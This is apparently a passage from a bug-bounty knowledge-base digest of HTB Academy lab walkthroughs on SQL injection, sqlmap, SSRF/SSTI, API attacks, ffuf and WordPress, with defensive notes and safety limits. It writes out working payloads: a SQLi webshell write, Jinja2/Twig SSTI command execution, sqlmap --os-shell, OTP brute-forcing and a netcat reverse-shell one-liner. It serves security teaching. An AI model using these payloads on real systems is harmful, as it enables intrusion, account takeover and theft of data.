- Privilege check in-band: `jp' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -` → look for `FILE`.
- File read: `jp' UNION SELECT 1, LOAD_FILE("/var/www/html/search.php"), 3, 4-- -` → use View Source (PHP renders invisibly in HTML); follow includes (`config.php`) to DB creds. Floor: report creds, never use them.
- Write precondition: `jp' UNION SELECT 1, variable_name, variable_value, 4 FROM information_schema.global_variables where variable_name="secure_file_priv"-- -` → empty = unrestricted, path = confined, NULL = disabled. (MySQL 8 moved this to `performance_schema.global_variables`; `SELECT @@secure_file_priv` works everywhere.)
- File write: `jp' union select "",'<?php system($_REQUEST[0]); ?>', "", "" into outfile '/var/www/html/shell.php'-- -` then `/shell.php?0=id`. Webroot may be non-writable while app subdirs are (`/var/www/html/dashboard/shell.php` worked) — try dirs seen in URLs. BB floor: OUTFILE is operator-fires with explicit approval and a benign canary text file only (it is a persistent write on the target).
- Blind (takeaway only): boolean `AND 1=1` vs `AND 1=2`, time `SLEEP()`.
### Maps to
- methodology/cards/vuln/sql-injection.md, methodology/cards/vuln/mysql-injection.md, methodology/cards/vuln/sql-login-bypass.md, methodology/cards/vuln/mysql-ssrf.md, methodology/cards/tool/sqlmap.md
- skills: `sqli`

## HTB Labs: Part 18 - SQLMap Essentials
source: https://3bdo-fathi.github.io/posts/htb-academy-part-18-sqlmap-essentials/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-18-sqlmap-essentials.md
relevance: web-bb-core (tooling)
FLOOR FRAMING: the labs use `--dump` on whole tables/DBs. In BB, stop at proof: `--banner --current-user --current-db --is-dba`, then at most ONE row of your own/planted data (`-D x -T y -C col --where "<own row>"` or `--start=1 --stop=1`). `--risk=3` adds OR-based payloads that can mass-UPDATE/DELETE when the sink is a write statement — only on read sinks, with operator approval. `--file-write`/`--os-shell` are operator-fires + explicit approval, benign canary only.
### Topics (complete)
- Key takeaways — targets via `-u`, `--data`, `-r` request file; techniques `BEUST` (Boolean, Error, Union, Stacked, Time); tamper scripts (`space2comment`, `charencode`, `randomcase`); `--threads`; `--os-shell`/`--os-cmd`
- SQLi types — UNION is fastest, then error-based (retrieves ~200-byte "chunks" per request)
- Running SQLMap on an HTTP request — POST body (`--data 'id=1' --method POST`)
- Cookie injection — `--cookie="id=1"` needs `--level` ≥2 (lab used 5)
- JSON body — `--data='{"id": 1}' --header="Content-Type: application/json"`
- Attack tuning — `--level=5 --risk=3` for OR-based case 5; non-standard param `?col=id` (identifier context) case 6; `--union-cols=5` when UNION column count is unusual case 7; `--no-cast` to avoid casting issues/empty results
- Database enumeration — `-D testdb -T flag1 --dump`
- Advanced enumeration — `--search -C style` (column name search), `--columns`, `-C name,password --where "name LIKE '%Kimberly%'"`
- Bypassing protections — anti-CSRF token `--csrf-token="t0ken"`; unique per-request value `--randomize=uid`; UA blacklist `--random-agent`; char filter on `<>` via `--tamper=between`
- OS exploitation — `--is-dba`, `--file-read` (output saved under `~/.local/share/sqlmap/output/<ip>/files/`), `--file-write`/`--file-dest`, `--os-shell`
- Skills assessment — GET pages and obvious forms not injectable; the vulnerable request is a JS-driven POST (shop item add-to-cart) found only by proxying the UI; saved as `request.txt` → `sqlmap -r request.txt --tamper=between ...` → narrow to `-D production -T final_flag`
- Defense / MITRE — T1190, T1003, CWE-89; detect default `sqlmap/X.X` UA, rate-limit error-heavy streams, audit query volume per request
### Techniques, checks & commands
- POST: `sqlmap -u "http://<t>/case2.php" --data='id=1' --method POST --batch`
- Cookie: `sqlmap -u "http://<t>/case3.php" --cookie="id=1" --level=5 --risk=3 --batch --dbs` (cookies tested only at level ≥2; headers like UA/Referer at level ≥3).
- JSON: `sqlmap -u "http://<t>/case4.php" --data='{"id": 1}' --header="Content-Type: application/json" --level=5 --risk=3 --batch --dbs` (mark the injection point with `*` in the JSON if auto-detect misses).
- OR-only / hard boundary: `--level=5 --risk=3`; `--no-cast` when values come back empty or garbled (disables payload casting).
- Column/identifier param: `sqlmap -u "http://<t>/case6.php?col=id" --level=5 --risk=3 -T flag6 --no-cast` — sqlmap can handle ORDER-BY/column-name sinks given high level.
- UNION column hint: `--union-cols=5` (also `--union-char`, `--union-from`) when auto-detection fails.
- Targeted extraction: `-D testdb -T users --columns`; `-D testdb -T users -C name,password --where "name LIKE '%Kimberly%'"`; `--search -C style` (finds columns like `PARAMETER_STYLE` in information_schema). BB: use `--where` to fetch only your own planted row.
- Anti-CSRF: `--data="id=1&t0ken=<v>" --csrf-token="t0ken"` (sqlmap re-fetches the token each request; add `--csrf-url` if it lives on another page).
- Unique-value param: `--randomize=uid` on `?id=1&uid=12345` (regenerates uid each request).
- UA blocking: `--random-agent` (default UA `sqlmap/1.x` is blocklisted widely — always set it); sqlmap's end-of-run hint suggested it.
- Character filter: `--tamper=between` (replaces `>` with `NOT BETWEEN 0 AND #`, `=` with `BETWEEN # AND #`) — chosen by trial; others `space2comment`, `charencode`, `randomcase`.
- DBA/file: `--is-dba` → True; `--file-read "/var/www/html/flag.txt"` → local copy `~/.local/share/sqlmap/output/<ip>/files/_var_www_html_flag.txt`; `--file-write "shell.php" --file-dest "/var/www/html/shell.php"`; `--os-shell` (uploads its own stager).
- Request-file workflow: capture the real UI request (here a JS POST not discoverable by ffuf/gobuster), save it (Burp "Copy to file" or export from the Chrome HAR), run `sqlmap -r request.txt`; narrow scope with `-D/-T` instead of a full run.
- Speed: UNION > error-based (~200-byte chunks) > boolean/time; `--threads` for blind.
### Maps to
- methodology/cards/tool/sqlmap.md, methodology/cards/vuln/sql-injection.md, methodology/cards/vuln/mysql-injection.md, methodology/cards/vuln/second-order-injection-sqlmap.md, methodology/cards/vuln/proxy-waf-protections-bypass.md
- skills: `sqli`, `waf-bypass`

## HTB Labs: Part 20 - Server-side Attacks
source: https://3bdo-fathi.github.io/posts/htb-academy-part-20-server-side-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-20-server-side-attacks.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — SSRF to loopback/internal/cloud metadata (`169.254.169.254`), XXE (file read, internal scan, blind OOB — named only, no lab), SSTI→RCE (Jinja2, Twig, Freemarker), egress filtering + DTD disabling as controls
- Identifying SSRF — availability checker posts `dateserver=<url>`; point it at `http://127.0.0.1` → local page returned; internal port discovery via ffuf over ports with a "Failed to connect to" filter → port 8000
- Exploiting SSRF — enumerate pages on the internal vhost `dateserver.htb` through the SSRF (`FUZZ.php`, filter Apache 404 footer) → `admin.php`
- Blind SSRF — only a generic "Something went wrong!" vs different response; still enough for port-state oracle → 5000
- Identifying SSTI — decision tree `${7*7}` → `{{7*7}}` → `{{7*'7'}}` (7777777 Jinja / 49 Twig)
- Exploiting SSTI – Jinja2 — `self.__init__.__globals__.__builtins__.__import__('os').popen(...)`
- Exploiting SSTI – Twig — `{{ ['cmd'] | filter('system') }}`
- Exploiting SSI injection — `<!--#exec cmd="..." -->` (Apache/IIS SSI)
- Exploiting XSLT injection — payload submitted in an input field (shown only in screenshots; no text payload in post)
- Skills assessment — page-load POST with param `api=<internal URL>?id=FusionExpress01` (SSRF-shaped carrier) → SSTI in the nested `id` → Twig; spaces rejected → `${IFS}`
- Defense / MITRE — T1190, T1552.005, T1059; CWE-918/611/1336; block RFC1918 + `169.254.169.254/32` egress, `libxml_disable_entity_loader(true)`, never concatenate input into templates
### Techniques, checks & commands
- SSRF observable: a body param holding a URL/hostname of a backend the server calls (`dateserver=http://dateserver.htb/availability.php`, `api=http://.../?id=...`) — often visible only in proxy/HAR on page load, not in the UI.
- Confirm: replace with `http://127.0.0.1` → app's own page comes back (or a distinct error). Unlike an external scan, nmap can't see loopback-only services; only the SSRF can.
- Port-state oracle via error text: closed port gives a fixed message ("Failed to connect to" / blind "Something went wrong!"); open differs. Lab: `seq 1 10000 > ports.txt; ffuf -w ./ports.txt -u http://<t>/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "dateserver=http://127.0.0.1:FUZZ/&date=2024-01-01" -fr "Failed to connect to" -s`. BB floor: a short curated port list (80,443,3000,5000,6379,8000,8080,8443,9200…), low rate, stop at one internal banner.
- Internal content discovery through SSRF: `ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -u http://<t>/index.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "dateserver=http://dateserver.htb/FUZZ.php&date=2024-01-01" -fr "Server at dateserver.htb Port 80"` (filter the internal Apache 404 signature) → `admin.php`. Floor: proving one internal-only page is reachable is the ceiling; small wordlist, low rate.
- SSTI fingerprint tree: `${7*7}` (no eval) → `{{7*7}}`=49 → `{{7*'7'}}`: `7777777` Jinja2 / `49` Twig.
- Jinja2 exec: `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` (BB: `id` only).
- Twig exec: `{{ ['id'] | filter('system') }}`; spaces filtered → `{{['cat${IFS}/etc/hostname']|filter('system')}}` (shell expands `${IFS}` after Twig passes the string to system()).
- SSI: `<!--#exec cmd="id" -->` in a field rendered by an `.shtml`/SSI-enabled page (Apache mod_include, IIS).
- XSLT: input reflected into an XSL transform → vendor fingerprint then `php:function`/extension exec (lab payload not in text).
- Chained carrier: SSTI may sit inside a param of the URL that an SSRF-style `api=` parameter forwards (`api=http://internal/?id={{7*7}}`) — test injection classes in nested URL params, URL-encoding the inner payload.
- Cloud metadata (takeaway only): `169.254.169.254` via SSRF — floor: one index path, then ONE credential document unless the program's rules forbid it, secret values redacted at capture, never used; no sweeps.
### Maps to
- methodology/cards/vuln/ssrf-server-side-request-forgery.md, methodology/cards/vuln/cloud-ssrf.md, methodology/cards/vuln/ssti-server-side-template-injection.md, methodology/cards/vuln/jinja2-ssti.md, methodology/cards/vuln/server-side-inclusion-edge-side-inclusion-injection.md, methodology/cards/vuln/xslt-server-side-injection-extensible-stylesheet-language-transformations.md, methodology/cards/vuln/xxe-xee-xml-external-entity.md
- skills: `ssrf`, `ssti`, `ssi-esi-injection`, `xxe`, `xml-injection`

## Bucket summary (htb-web-a)
- posts covered: 9/9 (all read in full). Caveat: these are HTB lab walkthroughs where much detail lives in screenshots (`[img: ...]`); payloads shown only in images (e.g. the XSLT RCE payload in Part 20, the ReconSpider script source, Burp UI states) are not recoverable from text and are noted as such.
- new-card candidates:
  - default-credentials — vendor/appliance/staging default creds on Basic-auth and admin forms (SecLists Default-Credentials lists, hydra -C); currently only implied across login-bypass / tech cards.
  - client-side-controls-bypass — HTML5 `pattern=`, `type=number`, `disabled` buttons, JS-only validation as the sole gate (Parts 8, 14); partially touched by business-logic / login-bypass but no dedicated card.
  - weak-password-policy / credential-guessability — policy disclosure at signup, policy-trimmed guess space, finite security-question answers; spread across rate-limit-bypass / reset-password / registration, no single card.
- arsenal candidates: none (textbook HTB Academy lab material, no real-world bug or novel primitive).
- floor flags (mark reference-only in the integrated KB):
  - Part 6 & 7: credential brute-forcing / password spraying / OTP and reset-token brute force against accounts (re-cast as low-volume rate-limit/lockout testing on controlled accounts only); SSH/FTP service brute force and post-access lateral brute on 127.0.0.1 (infra, out of web BB scope); cupp/username-anarchy profiling of a named person (OSINT-on-individuals — only for your own test identities).
  - Part 9: RFI reverse shell (`fsockopen` + `proc_open('/bin/sh')`, `nc -lnvp 4444`); log/session poisoning writes persistent PHP into shared server logs/session files.
  - Part 17: `INTO OUTFILE` webshell writes (persistent file on target); full credential/hash extraction from users tables.
  - Part 18: sqlmap `--dump` of whole DBs, `--risk=3` (OR payloads can mass-modify on write sinks), `--file-write`, `--os-shell`.
  - Part 8 / 14 / 20: commands beyond `id` (`cat flag`, `find /`), Metasploit modules fired at targets; SSRF port sweep 1–10000 and internal wordlist fuzzing through the target (rate/availability concern — keep to short curated lists).
  - Part 6: author's FTP `get flag.txt` overwrote a file on the target (example of an unintended destructive side effect).

---

## HTB Labs: Part 1 - Getting Started - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-1-getting-started/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-1-getting-started.md
relevance: web-bb-support (mostly infra-internal walkthrough; web parts = dir enum, flat-file CMS data leaks, plugin upload RCE)
### Topics (complete)
- Module specs / key takeaways / exec summary — CPTS Part 1: lifecycle (recon → scan → vuln-id → exploit → post-exploit → report); Nmap; Nibbleblog upload RCE; sudo privesc
- Getting Started (banner grab) — raw TCP connect to read service banner (e.g. `SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.1`)
- Service Scanning — `-sV` version detection on a single port; `-p-` full port scan finds non-default ports (telnet on 2323)
- SMB share listing — smbclient / crackmapexec share listing and permission view with given creds
- Web Enumeration — gobuster + common.txt, robots.txt disallow reveals hidden admin login, creds left in HTML comment
- Public Exploits — version banner on page ("Simple Backup Plugin 2.7.10") → public path-traversal exploit reads /flag.txt
- Privilege Escalation — `sudo -l` lateral move to user2; world-readable /root/.ssh/id_rsa reused for root SSH
- Nibbles Enumeration — nmap -sV → Apache 2.4.18
- Nibbles Initial Foothold — HTML comment points at /nibbleblog/; gobuster subpath; README leaks version 4.0.3; /content/private/ listing (users.xml, config.xml) leaks admin username + password hint; My Image plugin upload of PHP → RCE (CVE-2015-6967)
- Nibbles privesc — tty upgrade, personal.zip, LinEnum, writable sudo-able monitor.sh appended with reverse shell
- Knowledge Check — GetSimple CMS: /data/users/admin.xml exposes SHA1 hash (cracks to admin), admin panel "Support" shows version 3.3.15 → Metasploit GetSimpleCMS module; sudo php → root
- Defense blueprint / MITRE (T1190, T1059.004, T1548.003, T1046) / CWE-78, CWE-434, CWE-269 / detection (web server spawning shells, sudoers script edits, WAF multipart PHP signatures)
### Techniques, checks & commands
- Banner grab: `nc <ip> <port>`; versions: `nmap <ip> -p 8080 -sV`; all ports: `nmap <ip> -p-`; scripts: `-sC`, SYN: `-sS`.
- SMB (infra): `smbclient -L //<ip> -U bob`; `nmblookup -A <ip>`; `crackmapexec smb <ip> --shares -u bob -p <pw> -d WORKGROUP` (shows per-share perms); `smbclient -U bob \\\\<ip>\\users`.
- Content discovery: `gobuster dir -u http://<ip>:<port>/ -w /usr/share/seclists/Discovery/Web-Content/common.txt`; re-run against every discovered sub-app path (`/nibbleblog`).
- Always read robots.txt — Disallow entries name paths the wordlist missed (`/admin-login-page.php`).
- View source on every page: dev comments leaking creds or hidden app paths (`<!-- /nibbleblog/ directory -->`).
- Version disclosure sources: `/README`, admin "Support" page, footer banners → search Exploit-DB / Metasploit (`search GetSimpleCMS`, `use 1`, `set RHOSTS`, `set LHOST`, `exploit`).
- Flat-file CMS data exposure: browse `/nibbleblog/content/private/` (users.xml = usernames, config.xml = site words usable as password guesses) and GetSimple `/data/users/admin.xml` (SHA1 password hash) — directory listing + XML data stores = credential leak.
- Hash ID then crack (hash-analyzer → SHA1 → lookup) — in BB: report hash exposure; never use recovered creds (Floor 1.3).
- Plugin upload RCE: Nibbleblog "My Image" plugin accepts `.php`; upload as same name as existing plugin file (`image.php`), reach at `/nibbleblog/content/private/plugins/my_image/image.php`. BB-safe proof: a PHP file echoing a unique marker, not a reverse shell.
- Lab reverse shell (reference only): `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ip> 4444 >/tmp/f`; listener `nc -lnvp 4444`; tty: `python3 -c 'import pty; pty.spawn("/bin/bash")'`.
- Linux privesc (infra): `sudo -l`; `find / -type f -name id_rsa 2>/dev/null`; `chmod 600 id_rsa; ssh -i id_rsa root@<ip> -p <port>`; LinEnum via `python -m http.server 8080` + `wget`; append to sudo-run writable script; `sudo -u root /usr/bin/php -r 'system("/bin/bash");'` (GTFOBins).
### Maps to
- methodology/cards/recon/pentesting-methodology.md, methodology/cards/recon/fuzzing.md, methodology/cards/vuln/file-upload.md, methodology/cards/tech/pentesting-web.md; skills `web-fuzzing`, `file-upload`, `info-and-document-disclosure`, `tech-cms-apps`

## HTB Labs: Part 15 - Vulnerability Assessment - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-15-vulnerability-assessment/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-15-vulnerability-assessment.md
relevance: reference-only (network vuln-scanner report reading; thin)
### Topics (complete)
- Key takeaways — credentialed vs non-credentialed scans, CVSS v3.1 vector triage, manual false-positive elimination before reporting, asset risk prioritisation, patch roadmap
- Vulnerability Assessment (Nessus authenticated Windows scan) — find SMB shares (`wsus`), scan target, highest-criticality plugin ID (156032), plugin 26925 = "VNC Server Unauthenticated Access" on 5900
- OpenVAS skill assessment — Assets > Operating Systems (ubuntu); Scans > Vulnerabilities filter `ftp` → "Anonymous FTP Login Reporting" (cross-check host IP to avoid attributing another host's finding); Configurations > Targets for scanned IP; filter `http` → "Cleartext Transmission of Sensitive Information via HTTP"
- Defense / MITRE T1595.002, T1046 / CWE-1035, CWE-937 / detection (scan bursts via NetFlow/Suricata, CVSS+exploit-maturity patch priority)
### Techniques, checks & commands
- Nessus UI: open scan → host → search results text ("SMB share"); plugin lookup by ID via URL path `/<pluginID>`; plugin output carries port/service.
- OpenVAS UI navigation: Assets > Operating systems; Scans > Vulnerabilities (keyword filter); Configurations > Targets.
- Triage rule (applies to BB): scanner output is a lead, not a finding — verify at protocol level and confirm the finding belongs to the in-scope host IP before reporting; "cleartext HTTP" and similar scanner-only items are typically informational in BB.
- Severity: read the CVSS v3.1 vector, not just the score; weigh exploit maturity.
### Maps to
- methodology/cards/recon/pentesting-methodology.md; skills `triage-validation`, `bb-doctrine-reporting` (scanner-output-is-not-a-finding)

## HTB Labs: Part 23 - API Attacks - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-23-api-attacks/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-23-api-attacks.md
relevance: web-bb-core (OWASP API Top 10 2023 walk-through on a Swagger-documented .NET/Kestrel REST API)
### Topics (complete)
- Key takeaways — undocumented API versions / staging / Swagger discovery; BOLA; mass assignment (`is_admin:true`, `role:administrator`); GraphQL introspection + depth limits; missing rate limits & token tampering
- API Attacks intro — fingerprint the server from `Server:` header (Kestrel = ASP.NET Core); read `/swagger` to map groups (Roles → `/api/v1/roles/current-user`)
- API1 Broken Object Level Authorization — sign in via Swagger auth endpoint, paste JWT into "Authorize", iterate `/api/v1/suppliers/quarterly-reports/{ID}` 1..10
- API2 Broken Authentication — password-reset OTP is 4 digits with no attempt limit; request email-OTP then brute `/passwords/resets` with ffuf
- API3 Broken Object Property Level Authorization — excessive data exposure (`/api/v1/supplier-companies` returns every company incl. sensitive fields) + mass assignment (order-item `Quantity`/`NetSum` client-controlled)
- API4 Unrestricted Resource Consumption — SMS-OTP endpoint accepts unlimited sends (11th request trips the lab)
- API5 Broken Function Level Authorization — customer token can call `/api/v1/customers/billing-addresses` that returns all customers' addresses
- API6 Unrestricted Access to Sensitive Business Flows — same endpoint used to pull a specific user's street address by ID
- API7 Server Side Request Forgery — `PNGPhotoFileURI` set to `file:///etc/flag.conf`; POST creates, PATCH triggers the vulnerable fetch, GET `/api/v1/products/{ID}/photo` returns base64 file
- API8 Security Misconfiguration — SQLi in path param `/api/v1/suppliers/{Name}/count` (`laptop' OR 1=1 --`); `Access-Control-Allow-Origin: *` header flagged
- API9 Improper Inventory Management — old `/api/v0/supplier-companies/deleted` still live, leaks soft-deleted records
- API10 Unsafe Consumption of APIs — v1 trusting v0 `/api/v0/suppliers/deleted` data would import its password hashes
- Capstone — v2 sign-in → jq filter suppliers with a security question → ffuf two-wordlist brute of security-question-answer reset → SSRF via `ProfessionalCVPDFFileURI=file:///flag.txt` PATCH → GET `/api/v2/suppliers/current-user/cv` base64
- Defense / MITRE T1190, T1059, T1552 / CWE-284, CWE-287, CWE-942 / detection (controller-level ownership checks, per-token rate quotas, schema validation)
### Techniques, checks & commands
- Fingerprint: `curl http://<host>:<port> -I` → `Server: Kestrel` (ASP.NET Core). Docs: browse `/swagger` (and `/swagger/v1/swagger.json`); every group/endpoint is a test row.
- Swagger auth flow: call sign-in endpoint → copy `jwt` → "Authorize" button sets `Authorization: Bearer <jwt>` for all calls.
- BOLA sweep (controlled ids only in BB): `for var in {1..10}; do curl -s "http://<h>/api/v1/suppliers/quarterly-reports/$var" -H 'accept: application/json' -H "Authorization: Bearer $T"; done | grep -i <marker>` — signal: objects belonging to other tenants returned for your token.
- OTP brute (lab; BB = prove limit absence at low N on own account): `ffuf -u http://<h>/api/v1/authentication/customers/passwords/resets -X POST -H "Content-Type: application/json" -d '{"Email":"<victim>","OTP":"FUZZ","NewPassword":"<pw>"}' -w /usr/share/seclists/Fuzzing/4-digits-0000-9999.txt -fr "false"` — `-fr` filters responses matching regex `false`.
- Two-position brute (clusterbomb-style): `-w emails.txt:FUZZ -w colors.txt:FUZ2` with body `{"SupplierEmail":"FUZZ","SecurityQuestionAnswer":"FUZ2",...}` `-fr "false" -s` — security-question answers (favourite colour) have tiny keyspaces.
- Pre-filter candidates with jq: `jq '.suppliers[] | select(.securityQuestion != "SupplierDidNotProvideYet")'` — only accounts with a set question are attackable.
- Excessive data exposure: compare list endpoint JSON vs UI fields; extra fields (emails, hashes, flags) = API3.
- Mass assignment on order items: client supplies `Quantity` and `NetSum` → server trusts computed price field (BB: demonstrate on own order, stop before payment).
- Resource consumption: repeat the SMS/email-OTP send N times; absence of 429 = cost-abuse (BB: tiny N, own number/mailbox).
- BFLA: call admin-ish collection endpoints (`/billing-addresses`, `/customers`) with a low-priv token — full dataset returned = BFLA; one record is proof.
- SSRF via stored URI fields: any `*FileURI`/`*URL` property on a resource → set `file:///etc/hostname` (benign) → the fetch may only fire on the update (PATCH) path, not create → read via the sibling binary endpoint (`/photo`, `/cv`) which returns base64; decode with `base64 -d`.
- SQLi in REST path segments: `/suppliers/<value>/count` with `' OR 1=1 --` → count jumps = injectable path param.
- Version drift: swap `/api/v1/` → `/api/v0/` (and `/v2/`); old versions keep endpoints (`/deleted`) removed from current docs and skip newer authz.
- Unsafe consumption: data pulled from an older/third-party API into a newer one is trusted unsanitised (hashes, injected fields propagate).
- CORS: `Access-Control-Allow-Origin: *` on an API is a misconfig note; exploitable only if credentials aren't required or tokens are in non-cookie headers readable cross-origin (usually informational).
### Maps to
- methodology/cards/vuln/web-api-pentesting.md, methodology/cards/vuln/idor.md, methodology/cards/vuln/mass-assignment-cwe-915.md, methodology/cards/vuln/reset-password.md, methodology/cards/vuln/rate-limit-bypass.md, methodology/cards/vuln/ssrf-server-side-request-forgery.md, methodology/cards/vuln/sql-injection.md, methodology/cards/vuln/cors-bypass.md, methodology/cards/tech/swagger-openapi-ui.md; skills `api-misconfig`, `idor`, `ssrf`, `ato`, `rate-limit-bypass`

## HTB Labs: Part 24 - Introduction to Penetration Testing - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-24-introduction-to-penetration-testing/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-24-introduction-to-penetration-testing.md
relevance: reference-only (pentest theory quiz; no technique content)
### Topics (complete)
- Key takeaways — frameworks PTES, NIST SP 800-115, OSSTMM; RoE scoping (boundaries, comms, emergency procedures); vuln lifecycle discovery → validation → risk → verified remediation; report structure (exec summary, risk matrix, reproducible steps); ethics & responsible disclosure
- Test types — black box = no prior knowledge of infrastructure (simulated external attacker)
- Areas and domains of testing — network infrastructure testing as the base domain
- Ethics — first principle "Do No Harm" (no damage, no data corruption, no business disruption, short- and long-term)
- Cloud security testing — access-control phase assesses IAM (Identity and Access Management) policies
- Physical security testing — starts with OSINT (public info, satellite imagery, social media)
- Social engineering — physical SE: tailgating, delivery impersonation, "forgot my badge" pretext
- Defense / MITRE TA0043, TA0001, TA0004, TA0008 / CWE-1035 / detection (audit trails, RoE critical-finding channel, purple teaming)
### Techniques, checks & commands
- No commands. Process points that map to the BB Floor: "Do No Harm" == Floor §1.4; RoE/scope definition == Floor §1.1 scope gate; lifecycle "validate then verify remediation" == FINDING-LIFECYCLE verify-fix; report must carry reproducible steps + risk rating.
### Maps to
- methodology/cards/recon/pentesting-methodology.md; skills `bb-doctrine-reporting`, `redteam-mindset`

## HTB Labs: Part 26 - Attacking Web Applications with Ffuf - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-26-attacking-web-applications-with-ffuf/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-26-attacking-web-applications-with-ffuf.md
relevance: web-bb-core (content/vhost/param/value discovery with ffuf)
### Topics (complete)
- Key takeaways — Go multithreaded ffuf; dir + extension fuzzing incl. backups (`.bak`, `.old`); hidden GET/POST params; vhost via Host header; filter calibration `-fc` / `-fs` / `-fw`
- Directory Fuzzing — `directory-list-2.3-small.txt` against `/FUZZ`, `-s` silent mode
- Page Fuzzing — extension discovery first against a known stem (`indexFUZZ` + `web-extensions.txt`), then page names with fixed extension; or both at once with two keywords (slow, ~10 min)
- Recursive Fuzzing — `-recursion -recursion-depth 1 -e .php -v`, filter empty bodies
- Sub-domain Fuzzing — public DNS-resolved subs via `https://FUZZ.domain/`
- Filtering Results (VHost fuzzing) — non-public vhosts via `Host: FUZZ.academy.htb` against the IP; every miss returns the default page with identical size → filter it with `-fs`; requires /etc/hosts mapping
- Parameter Fuzzing - GET — `?FUZZ=key` with `burp-parameter-names.txt`, filter default-size
- Parameter Fuzzing - POST / Value Fuzzing — `-X POST -d 'id=FUZZ'` + `Content-Type: application/x-www-form-urlencoded`; generate numeric list with `seq`; browser can't send POST → replay with curl
- Capstone — vhost brute (test, archive, faculty) → per-vhost extension fuzz (php, phps, php7) → recursive dir fuzz finds `/courses` → 4-keyword fuzz SUB×PATH×FUZZ×EXT finds `linux-security.php7` ("You don't have access!") → POST param fuzz (`user`, `username`) → value fuzz with merged SecLists names → `username=harry`
- Defense / MITRE T1595.002, T1083 / CWE-200, CWE-548 / detection (req/s spikes with 404/403 ratio, `limit_req`, `Options -Indexes`, remove `.bak/.old/.swp`)
### Techniques, checks & commands
- Directory: `ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ -u http://<h>/FUZZ -s`.
- Extension discovery: `ffuf -w /usr/share/seclists/Discovery/Web-Content/web-extensions.txt:FUZZ -u http://<h>/indexFUZZ` (the wordlist entries include the dot). Note servers may accept alternate PHP handlers `.phps`, `.php7` — feed them into page fuzzing and upload-bypass lists.
- Page names: `ffuf -w directory-list-2.3-small.txt:FUZZ -u http://<h>/blog/FUZZ.php -s`.
- Combined name+ext: `ffuf -w dir-list.txt:FUZZ1 -w web-extensions.txt:FUZZ2 -u http://<h>/blog/FUZZ1FUZZ2 -mc 200 -fs 0` (cartesian, slow).
- Recursion: `ffuf -w ...:FUZZ -u http://<h>/FUZZ -recursion -recursion-depth 1 -e .php -v -mc 200 -fs 0` (`-v` prints full URL so nested hits are readable; recursion only works with FUZZ at URL end).
- Public subdomains: `ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u https://FUZZ.inlanefreight.com/`.
- VHosts: map apex in `/etc/hosts`, then `ffuf -w subdomains-top1million-5000.txt:FUZZ -u http://academy.htb:<port>/ -H 'Host: FUZZ.academy.htb' -fs <default-size>` — run once unfiltered, note the repeating size (e.g. 986/985), re-run with `-fs`; every hit must also be added to /etc/hosts before browsing.
- GET params: `ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u http://admin.academy.htb:<port>/admin/admin.php?FUZZ=key -fs 798`.
- POST params: `ffuf -w burp-parameter-names.txt:FUZZ -u <url> -X POST -d 'FUZZ=key' -H 'Content-Type: application/x-www-form-urlencoded' -fs <size>` (PHP only parses POST bodies with that Content-Type).
- Values: `for i in $(seq 1 1000); do echo $i >> ids.txt; done` (or `-w <(seq 1 1000)`); `ffuf -w ids.txt:FUZZ -u <url> -X POST -d 'id=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -fs 768`; confirm `curl <url> -X POST -d 'id=73' -H 'Content-Type: application/x-www-form-urlencoded'`.
- Custom keywords + multi-wordlist: `-w found_subs.txt:SUB -w web-extensions.txt:EXT -u http://SUB.academy.htb:<port>/indexEXT`; 4-way: `-w subs:SUB -w paths:PATH -w dir-list:FUZZ -w exts:EXT -u http://SUB.academy.htb:<port>/PATHFUZZ.EXT -mc 200 -fs 0` (default mode clusterbomb = every combination; keep side lists tiny).
- Build composite value lists: `cat /usr/share/seclists/Usernames/Names/*.txt > allnames.txt`; post-filter several noise sizes from output: `... -mc 200 | sed -e '/Size: 780/,+3d' -e '/Size: 781/,+3d'` (better: `-fs 780,781`).
- Signal: a page returning a distinct message ("You don't have access!") = access-gated page worth param fuzzing; differing size/words per value = accepted value.
### Maps to
- methodology/cards/tool/web-tool-wfuzz.md, methodology/cards/recon/external-recon-methodology.md, methodology/cards/tech/pentesting-web.md, methodology/cards/vuln/web-vulnerabilities-methodology.md; skills `web-fuzzing`, `web2-recon`, `subdomain` (no ffuf/web-content-discovery card exists — see new-card candidates)

## HTB Labs: Part 27 - Hacking WordPress - Full Solutions
source: https://3bdo-fathi.github.io/posts/htb-academy-part-27-hacking-wordpress/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-27-hacking-wordpress.md
relevance: web-bb-core (WordPress enumeration + plugin LFI/unauth download + panel RCE)
### Topics (complete)
- Key takeaways — structure (`wp-admin`, `wp-content`, `wp-includes`, `wp-config.php` with DB creds + salts); version/plugin/theme/user enum via WPScan and REST; plugin CVEs (upload, SQLi, auth bypass); theme-editor RCE (`404.php`, `header.php`)
- WordPress Structure / directory listing — manually browse listable plugin dirs (`/wp-content/plugins/mail-masta/inc/`) → flag.txt
- User Enumeration — `/wp-json/wp/v2/users` returns id → slug (user 2 = ch4p)
- Login / XML-RPC — `system.listMethods` lists all callable methods (80 on target)
